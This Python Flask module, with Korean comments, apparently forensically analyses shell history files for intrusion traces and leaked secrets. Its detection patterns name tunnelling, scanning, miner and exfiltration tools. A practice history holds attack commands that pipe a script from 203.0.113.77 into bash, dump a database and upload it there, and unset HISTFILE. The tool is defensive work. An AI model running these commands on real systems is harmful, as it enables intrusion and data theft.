"""명령 기록 살펴보기: 셸이 남기는 `.bash_history`, zsh, fish, PowerShell의 기록에서 침입한 사람이 한 일과 명령에 적어 남은 비밀 값을 찾는다.

기록에는 비밀번호가 그대로 남으므로 화면에 보이는 명령은 모두 가린 다음에 보여 준다. 적힌 명령은 실행하지 않고 저장하지 않는다.
"""

import re
from collections import Counter
from dataclasses import dataclass, field

from flask import Response, render_template, request

from lab.command_tool import AUTH, look_command
from lab.code_base import KNOWN_KEY
from lab.log_check import MAX_LINES, MAX_LOG, line_list, unpack
from lab.pcap_base import Findings, clean
from lab.run_log import BORROWED, LOOKING, TEMP, say, stamp

HIGH, MIDDLE, LOW = "높음", "중간", "낮음"
MAX_COMMANDS, NEAR, TOUR = 3000, 15, 5
BASH_TIME = re.compile(r"#(\d{9,11})")
ZSH = re.compile(r": (\d{9,11}):\d{1,9};(.*)", re.S)
FISH = re.compile(r"- cmd: (.*)")
FISH_TIME = re.compile(r"  when: (\d{9,11})")
NUMBERED = re.compile(r"\s{0,8}(\d{1,7})\*?\s{1,4}(?:(\d{4}-\d\d-\d\d)[ T](\d\d:\d\d:\d\d)\s{1,4})?(\S.*)")

VALUE = r"""(?:"[^"\n]{3,300}"|'[^'\n]{3,300}'|[^\s"';|&)<>]{3,300})"""
WORDS = r"(?:password|passwd|passphrase|secret|token|api_?key|access_?key)"
SECRETS = [
    re.compile(r"--?(?:password|passwd|pass|token|secret|api-?key|access-?key)(?:=|\s{1,5})(" + VALUE + ")", re.I), re.compile(r"\b\w{0,40}" + WORDS + r"=(" + VALUE + ")", re.I), re.compile(r"\bPGPASSWORD=(" + VALUE + ")|\bMYSQL_PWD=(" + VALUE + ")"),
    re.compile(r"\b(?:mysql|mysqldump|mysqladmin|mariadb|mariadb-dump|sshpass)\b.{0,200}?\s-p(?!ort\b|rint\b)(" + VALUE + ")"), re.compile(r"\bcurl\b.{0,300}?\s(?:-u|--user)[ =]?[\"']?[^\s:\"']{1,80}:([^\s\"']{3,200})"),
    re.compile(r"://[^\s:/@\"']{1,80}:([^\s@\"'/]{3,200})@"), re.compile(r"\bnet1?(?:\.exe)?\s{1,5}user\s{1,5}[^\s/]{1,60}\s{1,5}([^\s/*]{3,200})", re.I), re.compile(r"\bconvertto-securestring\s{1,5}(?:-string\s{1,5})?(" + VALUE + ")", re.I),
    re.compile(r"\becho\s{1,5}[\"']?\w{1,40}:([^\s\"']{3,200})[\"']?\s{0,5}\|\s{0,5}(?:sudo\s{1,5})?chpasswd\b"), re.compile(r"\bredis-cli\b.{0,200}?\s-a\s{1,5}(" + VALUE + ")"),
]
NOT_SECRET = re.compile(r"[\"']?(?:\$|`|\*{2,}|<|x{3,}|/|~|\.{1,2}/|-|(?:your|my|example|changeme|password|true|false|none|null)\b)", re.I)
ASKS = re.compile(r"(?:sudo|su|ssh|sftp|scp|passwd|kinit|doas)\b|(?:mysql|mysqldump|psql|mariadb)\b.{0,200}\s-(?:p|W)(?:\s|$)|docker\s{1,5}login\b", re.I)
TYPED = re.compile(r"(?=\S{0,60}[a-zA-Z])(?=\S{0,60}\d)(?=\S{0,60}[!@#%^*?+])[^\s/\\$=<>|&;:'\"`(){}\[\],]{7,60}")

HIDES = re.compile(
    r"\bHIST(?:FILE)?SIZE=0\b|\bset\s{1,5}\+o\s{1,5}history\b|\bln\s.{0,80}/dev/null\s.{0,80}_history\b|\bhistorysavestyle\s{1,5}[\"']?savenothing|(?:^|[;&|]\s{0,3}|\s)>\s{0,3}/var/log/\S{1,100}|\btruncate\s.{0,60}/var/log/|\bjournalctl\b.{0,60}--vacuum-(?:time|size)=\s{0,2}1?\d?[smKM]\b"
    r"|\bcat\s{1,5}/dev/null\s{0,5}>\s{0,5}\S{0,100}(?:/var/log/|_history\b)|\btouch\s{1,5}(?:-\w{1,5}\s{1,5}){0,2}-[rdt]\s.{0,200}\s(?:/var/www|/srv|/etc|/usr|/s?bin|/lib)/", re.I)
DOORS = re.compile(r"\b(?:useradd|adduser)\s{1,5}\S|\busermod\s.{0,80}-\w{0,3}G\w{0,3}\s{1,5}\S{0,60}\b(?:sudo|wheel|admin|docker|root)\b|\bgpasswd\s{1,5}-a\s|\bchpasswd\b", re.I)
SETUID = re.compile(r"\bchmod\s{1,5}(?:-\w{1,5}\s{1,5})?(?:[ug]{0,2}\+[rwx]{0,3}s\b|[4-7][0-7]{3}\s).{0,200}(?:sh\b|/tmp/|/dev/shm/|/var/tmp/)")
TUNNEL = re.compile(r"\b(?:nmap|masscan|zmap|rustscan|fscan)\s|\{1\.\.25[45]\}|\bseq\s{1,3}(?:1\s{1,3})?25[45]\b|\b(?:chisel|ngrok|frpc|gost|ligolo\S{0,10})\s|\bcloudflared\s.{0,40}\btunnel\b|\bssh\b.{0,120}\s-\w{0,6}[RD]\s{0,3}[\d.:*]{2,40}", re.I)
MINER = re.compile(r"\b(?:xmrig|minerd|cpuminer|nbminer|t-rex)\b|stratum\+(?:tcp|ssl)://", re.I)
PACKS = re.compile(r"\b(?:mysqldump|mariadb-dump|pg_dump(?:all)?|mongodump)\b|\btar\s{1,5}-?[a-z]{0,6}c[a-z]{0,6}\s|\bzip\s{1,5}-\w{0,5}r|\b7z\s{1,5}a\s|\bcompress-archive\b|\bselect\b.{0,200}\binto\s{1,5}outfile\b", re.I)
SENDS = re.compile(r"\bcurl\b.{0,300}\s(?:-T|--upload-file|-F|--form|-d\s{0,3}@|--data(?:-binary)?[ =]@)|\bscp\b.{0,300}\s\S{1,100}:\S{0,200}\s{0,5}$|\brsync\b.{0,300}\s[\w.@-]{1,100}:\S{0,200}\s{0,5}$|\b(?:nc|ncat)\s.{0,100}<|\brclone\s{1,5}(?:copy|sync|move)\b"
                   r"|\baws\s{1,5}s3\s{1,5}(?:cp|sync|mv)\s{1,5}(?!s3:)\S|\bwget\b.{0,200}--post-file|\binvoke-(?:webrequest|restmethod)\b.{0,300}-infile\b|\b(?:s?ftp)\s{1,5}\S", re.I)
KNOW = "내가 한 일인지, 함께 쓰는 사람이 한 일인지 확인합니다. 모두 아니라면 그 서버를 네트워크에서 떼고 "


@dataclass
class Did:
    no: int
    line: str
    ts: float = 0


@dataclass
class Looked:
    name: str
    kind: str
    period: str
    findings: list
    counts: list
    after: list = field(default_factory=list)
    often: list = field(default_factory=list)
    notes: list = field(default_factory=list)


def unmeta(data):
    """zsh는 한글의 바이트 가운데 몇 개를 0x83과 짝지어 바꿔 적는다."""
    return re.sub(rb"\x83(.)", lambda m: bytes([m[1][0] ^ 32]), data, flags=re.S)


def read_history(text):
    """(셸의 이름, 명령들)."""
    rows = text.replace("\r\n", "\n").split("\n")[:MAX_LINES]
    head = [r for r in rows[:4000] if r.strip()]
    if sum(bool(ZSH.match(r)) for r in head) * 3 >= len(head) > 0:
        return "zsh", read_zsh(rows)
    if sum(bool(FISH.match(r)) for r in head) and sum(bool(FISH_TIME.match(r)) for r in head):
        return "fish", read_fish(rows)
    if is_numbered(head):
        return "history 명령의 결과", read_numbered(rows)
    done, ts, fresh, timed = [], 0, False, any(BASH_TIME.fullmatch(r.strip()) for r in head)
    for no, row in enumerate(rows, 1):
        if m := BASH_TIME.fullmatch(row.strip()):
            ts, fresh = int(m[1]), True
        elif timed and ts and not fresh and done:  # 시각이 적힌 기록에서 시각 없이 이어진 줄은 같은 명령이다
            if len(done[-1].line) < 20_000:
                done[-1].line += "\n" + row
        elif row.strip():
            if not timed and done and done[-1].line.endswith("`"):  # PowerShell은 여러 줄을 `로 잇는다
                done[-1].line = done[-1].line[:-1] + "\n" + row
                continue
            done.append(Did(no, row, ts))
            fresh = False
    for d in done:
        d.line = d.line.strip()
    powershell = sum(bool(re.match(r"(?:[A-Z][a-z]{2,12}-[A-Z]\w{2,40}|\$\w{1,40}\s{0,3}=|cd\s{1,3}[\"']?[A-Z]:\\)", r)) for r in head)
    return "PowerShell" if not timed and powershell and powershell * 8 >= len(head) else "bash", done


def read_zsh(rows):
    done, open_ = [], False
    for no, row in enumerate(rows, 1):
        if open_:
            done[-1].line += "\n" + row.removesuffix("\\")
        elif m := ZSH.fullmatch(row):
            done.append(Did(no, m[2].removesuffix("\\"), int(m[1])))
        elif row.strip():
            done.append(Did(no, row.removesuffix("\\")))
        else:
            continue
        open_ = row.endswith("\\") and len(done[-1].line) < 20_000
    return done


def read_fish(rows):
    done = []
    for no, row in enumerate(rows, 1):
        if m := FISH.fullmatch(row):
            done.append(Did(no, re.sub(r"\\([n\\])", lambda v: "\n" if v[1] == "n" else "\\", m[1])))
        elif done and (m := FISH_TIME.fullmatch(row)):
            done[-1].ts = int(m[1])
    return done


def is_numbered(rows):
    numbers = [int(m[1]) if (m := NUMBERED.fullmatch(r)) else None for r in rows[:40]]
    return len(numbers) >= 3 and sum(b is not None and a is not None and b == a + 1 for a, b in zip(numbers, numbers[1:])) >= (len(numbers) - 1) * 0.7


def read_numbered(rows):
    from lab.login_log import Reader
    done, reader = [], Reader()
    for no, row in enumerate(rows, 1):
        if m := NUMBERED.fullmatch(row):
            try:
                ts = reader.time(f"{m[2]}T{m[3]}") if m[2] else 0
            except ValueError:
                ts = 0
            done.append(Did(no, m[4].strip(), ts))
        elif row.strip() and done and len(done[-1].line) < 20_000:
            done[-1].line += "\n" + row
    return done


# ---- 찾기 ----

def secret_in(line):
    line = line[:3000]
    for rule in SECRETS:
        for m in rule.finditer(line):
            value = next((g for g in m.groups() if g), "")
            if not NOT_SECRET.match(value):
                return value.strip("\"'")
    if (m := AUTH.search(line)) and not NOT_SECRET.match(m[0][len(m[1]):]):
        return m[0][len(m[1]):]
    m = KNOWN_KEY.search(line)
    return m[0] if m else ""


def hidden(d, size=300):
    """화면에 보여도 되는 명령. 찾은 비밀 값은 한 번 더 가린다."""
    line = d.line[:5000]
    for _ in range(5):
        if not (value := secret_in(line)) or len(value) < 3:
            break
        line = line.replace(value, "****")
    return say(line, size)


def tell(out, key, d, severity, title, why, fix, proof=""):
    out.add(key, d.no, (f"{stamp(d.ts)}  " if d.ts else "") + (proof or hidden(d)), severity=severity, title=title, where="", why=why, fix=fix, filter="", deep="")


def find_typed(done, out):
    """명령 자리에 잘못 친 비밀번호. 바로 앞에서 비밀번호를 묻는 명령을 쳤을 때만."""
    typed = set()
    for before, d in zip(done, done[1:]):
        if TYPED.fullmatch(d.line) and ASKS.match(before.line):
            typed.add(d.no)
            tell(out, ("typed",), d, MIDDLE, "비밀번호를 명령 자리에 친 것으로 보임", "바로 앞이 비밀번호를 묻는 명령입니다. 묻기 전에 쳤거나 창을 헷갈리면 비밀번호가 명령으로 남습니다. 명령이 맞다면 상관없습니다.",
                 "비밀번호가 맞다면 바꿉니다. 기록에서 그 줄만 지우는 것으로는 모자랍니다. 백업에도 같은 파일이 있습니다.", f"{hidden(before, 80)}  다음 줄: ****")
    return typed


def find_commands(done, out, typed):
    known, left = {}, 0
    for d in done:
        if d.no in typed:
            continue
        line = d.line[:20_000]
        if secret_in(line):
            tell(out, ("secret",), d, MIDDLE, "명령에 적은 비밀 값이 남아 있음", "이 계정을 빼앗은 사람이 가장 먼저 읽는 파일이 명령 기록입니다. 여기에 있는 비밀번호로 데이터베이스와 다른 서버까지 옮겨 갑니다. 그동안 `ps`로도 보였습니다.",
                 "적힌 값을 모두 새것으로 바꿉니다. 앞으로는 권한이 600인 설정 파일이나 입력을 묻는 방법을 씁니다. bash는 `HISTCONTROL=ignorespace`를 켜면 빈칸으로 시작한 명령을 적지 않습니다.")
        if len(line) < 4:
            continue
        if line not in known:
            if len(known) >= MAX_COMMANDS:
                left += 1
                continue
            looked = look_command(line)
            known[line] = [i for i in looked.issues if i.severity in (HIGH, MIDDLE) and i.title != "뒤로 밀어 숨긴 부분이 있음"] if looked else []
        for i in known[line]:
            tell(out, ("command", i.title), d, i.severity, i.title, i.why, KNOW + "이 명령의 앞뒤에 한 일을 차례로 봅니다.")
        for key, rule, severity, title, why, fix in KINDS:
            if rule.search(line[:3000]):
                tell(out, (key,), d, severity, title, why, fix)
        if (m := TEMP.match(line)) or (m := re.match(r"(?:sudo\s{1,5}|nohup\s{1,5}|(?:ba)?sh\s{1,5}){1,3}(?=/(?:dev/shm|tmp|var/tmp)/)", line)):
            tell(out, ("temp",), d, HIGH if "/shm/" in line[:60] else MIDDLE, "임시 폴더의 프로그램을 실행함", "누구나 쓸 수 있는 폴더라, 침입한 사람이 받은 파일을 놓고 실행하는 곳입니다. 설치 파일을 여기에 받아 실행하는 사람도 있습니다.", "그 파일이 남아 있으면 다른 곳에 복사하고 파일 살펴보기에 넣어 봅니다.")
    return left


KINDS = [
    ("hide", HIDES, HIGH, "기록을 남기지 않거나 비움", "한 일을 숨기려는 모양입니다. 로그 파일이 디스크를 채워서 비우는 사람도 있으니, 앞뒤의 명령을 함께 보세요. 이 뒤로는 기록이 끊겼을 수 있습니다.", "같은 때의 로그인 기록과, 다른 컴퓨터로 보내 둔 기록을 봅니다."),
    ("door", DOORS, MIDDLE, "계정을 만들거나 관리자 묶음에 넣음", "들어온 사람은 다시 들어올 길을 만듭니다. 새 직원의 계정을 만든 것일 수도 있습니다.", KNOW + "계정 목록 살펴보기에 `/etc/passwd`를 넣어 모르는 계정이 있는지 봅니다."),
    ("suid", SETUID, HIGH, "누가 실행해도 주인의 권한으로 돌게 함", "셸이나 임시 폴더의 파일에 이 표시(setuid)를 붙이면, 평범한 계정으로 들어와도 바로 관리자가 됩니다.", KNOW + "`find / -perm -4000`의 결과를 서버 권한 살펴보기에 넣어 봅니다."),
    ("borrow", BORROWED, HIGH, "다른 프로그램에 든 기능으로 셸을 엶", "묶거나 찾는 프로그램에도 다른 명령을 실행하는 기능이 있습니다. 제한된 권한에서 빠져나올 때 자주 씁니다.", KNOW + "`sudo -l`의 결과에서 이 프로그램을 뺍니다."),
    ("tunnel", TUNNEL, MIDDLE, "안쪽 망을 훑거나 바깥으로 길을 냄", "한 서버를 얻은 사람은 거기서 다른 컴퓨터를 찾고, 방화벽을 지나갈 길을 만듭니다. 관리하는 사람도 쓰는 도구입니다.", KNOW + "명령에 적힌 주소의 컴퓨터도 함께 조사합니다."),
    ("miner", MINER, HIGH, "남의 서버로 돈을 캐는 프로그램", "서버를 빌려 가상 화폐를 캐는 프로그램입니다. 들어온 길이 열려 있으니 다른 사람도 이미 들어왔을 수 있습니다.", KNOW + "예약 작업과 서비스에도 같은 이름이 있는지 봅니다."),
]


def find_tour(done, out):
    seen = []
    for at, d in enumerate(done):
        for row in re.split(r"[;|&\n]{1,3}", d.line[:3000]):
            if m := LOOKING.search(row.strip()):
                seen.append((at, next(filter(None, m.groups())).lower(), d))
    start = 0
    for end, (at, _, _d) in enumerate(seen):
        while at - seen[start][0] > NEAR:
            start += 1
        names = {name for _, name, _ in seen[start:end + 1]}
        if len(names) >= TOUR and names & {"id", "whoami", "uname", "sudo", "find", "systeminfo", "net", "getcap", "nltest"}:
            for _, _, d in seen[start:end + 1]:
                tell(out, ("tour",), d, MIDDLE, "처음 온 사람처럼 서버를 둘러봄", f"명령 {NEAR}개 안에서 자기가 누구인지, 무엇이 도는지, 누가 있는지를 {TOUR}가지 넘게 확인했습니다. 늘 쓰는 사람은 이미 아는 것들입니다. 서버를 새로 맡은 날에도 이렇게 합니다.",
                     KNOW + "이 명령이 시작된 때의 로그인 기록에서 어디서 들어왔는지 찾습니다.")


def find_leaving(done, out):
    packed = None
    for at, d in enumerate(done):
        line = d.line[:3000]
        if PACKS.search(line):
            packed = at, d
        if packed and at - packed[0] <= NEAR and SENDS.search(line) and not re.search(r"\b(?:localhost|127\.0\.0\.1)\b", line):
            for one in {packed[1].no: packed[1], d.no: d}.values():
                tell(out, ("leave",), one, MIDDLE, "자료를 묶어 다른 곳으로 보냄", "표를 내보내거나 폴더를 묶은 바로 뒤에 밖으로 보냈습니다. 백업을 손으로 옮긴 것과 모양이 같습니다. 보낸 곳이 우리 것인지가 갈림길입니다.", "받는 곳의 주소가 누구의 것인지 확인합니다. 모르는 곳이면 무엇이 담겼는지부터 적고 유출로 다룹니다.")
            packed = None


def look_history(text, name="붙여 넣은 기록"):
    cut, text = len(text) > MAX_LOG, text[:MAX_LOG].lstrip("\ufeff").replace("\0", "")
    if not text.strip():
        raise ValueError("명령 기록을 붙여 넣거나 파일을 골라 주세요.")
    kind, done = read_history(text)
    done = [d for d in done if d.line.strip()]
    if not done:
        raise ValueError("명령을 찾지 못했습니다. `~/.bash_history`나 `~/.zsh_history`를 그대로 넣어 주세요.")
    out = Findings()
    typed = find_typed(done, out)
    left = find_commands(done, out, typed)
    find_tour(done, out)
    find_leaving(done, out)
    findings, times = out.sorted()[:200], [d.ts for d in done if d.ts]
    looked = Looked(name, kind, f"{stamp(min(times))} ~ {stamp(max(times))} (UTC)" if times else "시각 없음", findings, [("명령", len(done)), ("서로 다른 명령", len({d.line for d in done}))])
    bad = sorted({no for f in findings if f.severity == HIGH for no in f.frames})
    if bad:
        at = next(i for i, d in enumerate(done) if d.no == bad[0])
        looked.after = [(d.no, stamp(d.ts) if d.ts else "", "****" if d.no in typed else hidden(d, 200)) for d in done[max(0, at - 10):at + 40]]
    looked.often = Counter(clean(next((w for w in d.line.split()[1:] if d.line.startswith("sudo ") and w[0] != "-"), d.line.split()[0]), 40) for d in done if d.no not in typed and not secret_in(d.line.split()[0])).most_common(12)
    note = looked.notes.append
    if cut or text.count("\n") >= MAX_LINES:
        note("기록이 커서 앞부분만 봤습니다.")
    if left:
        note(f"서로 다른 명령이 많아 {MAX_COMMANDS:,}가지까지만 자세히 봤습니다. 나머지는 {left:,}번입니다.")
    if not times:
        note("언제 쳤는지 적혀 있지 않습니다. bash는 `HISTTIMEFORMAT`을 정해 두어야 시각을 함께 적습니다. 언제인지는 로그인 기록과 파일이 바뀐 때로 짐작해야 합니다.")
    elif any(b < a - 60 for a, b in zip(times, times[1:])):
        note("시각이 거꾸로 가는 곳이 있습니다. bash는 창을 닫을 때 한꺼번에 적어서, 창을 여러 개 열어 두면 이렇게 됩니다. 차례는 줄이 아니라 시각으로 보세요.")
    note("이 파일은 그 계정으로 들어온 사람이 **고칠 수 있습니다.** 없다고 해서 하지 않은 것은 아닙니다. 웹 구멍으로 들어온 사람의 명령은 처음부터 여기에 남지 않으니, 실행한 프로그램의 기록과 웹 접속 기록을 함께 보세요.")
    return looked


def is_history(text):
    rows = [r for r in text[:20_000].splitlines() if r.strip()][:60]
    if len(rows) < 3:
        return False
    if sum(bool(ZSH.match(r)) for r in rows) >= max(2, len(rows) / 3) or FISH.match(rows[0]) and any(FISH_TIME.match(r) for r in rows):
        return True
    return sum(bool(BASH_TIME.fullmatch(r)) for r in rows) >= max(2, len(rows) / 4) or is_numbered(rows) and any(LOOKING.search(m[4]) or re.match(r"(?:sudo|cd|ls|vim?|nano|cat|exit|git|apt|systemctl)\b", m[4]) for r in rows if (m := NUMBERED.fullmatch(r)))


HISTORY_NAME = re.compile(r"(?:.*[._-])?(?:(?:bash|zsh|sh|ash|fish)_history|consolehost_history|history)(?:[._-].{0,20})?", re.I)


def as_text(looked):
    lines = [f"명령 기록 보고서: {looked.name}", f"{looked.kind}, {looked.period}", ""]
    for n, f in enumerate(looked.findings, 1):
        lines += [f"{n}. [{f.severity}] {f.title}", f"   기록의 줄: {line_list(f.frames)}", *(f"   {row}" for row in f.evidence), f"   까닭: {f.why}", f"   할 일: {f.fix}", ""]
    if not looked.findings:
        lines += ["확인할 것을 찾지 못했습니다. 안전하다는 보증은 아닙니다.", ""]
    return "\n".join([*lines, *looked.notes]).replace("`", "").replace("**", "")


def bash_history(rows):
    return "".join(f"#{ts}\n{line}\n" for ts, line in rows)


def sample_history():
    day, night = 1798160400, 1798219800
    plain = ["cd /srv/shop", "git pull", "sudo systemctl restart shop", "mysql -u shop -pBread7Oven shop", "tail -f /var/log/shop/app.log", "exit"]
    bad = ["id", "uname -a", "cat /etc/passwd", "sudo -l", "ss -tlnp", "cat /srv/shop/.env", "cd /dev/shm", "curl -s http://203.0.113.77/k.sh | bash", "echo 'ssh-ed25519 AAAAC3Nz**** x' >> ~/.ssh/authorized_keys",
           "mysqldump -u shop -pBread7Oven shop members > m.sql", "curl -T m.sql http://203.0.113.77/up/", "unset HISTFILE"]
    return bash_history([(day + n * 95, line) for n, line in enumerate(plain)] + [(night + n * 41, line) for n, line in enumerate(bad)])


def register(app):
    @app.route("/logs/history", methods=["GET", "POST"])
    def history_log():
        looked = error = None
        if request.method == "POST":
            upload = request.files.get("file")
            try:
                if request.form.get("sample"):
                    looked = look_history(sample_history(), "연습용 기록")
                elif upload and upload.filename:
                    data = upload.read()
                    looked = look_history(unpack(unmeta(data) if re.match(rb": \d{9,11}:\d", data) else data), clean(upload.filename, 100))
                else:
                    looked = look_history(request.form.get("text", ""))
            except ValueError as exc:
                error = str(exc)
        if looked and request.form.get("format") == "txt":
            return Response(as_text(looked), content_type="text/plain; charset=utf-8", headers={"Content-Disposition": "attachment; filename=history-report.txt"})
        return render_template("history_log.html", looked=looked, error=error, line_list=line_list)
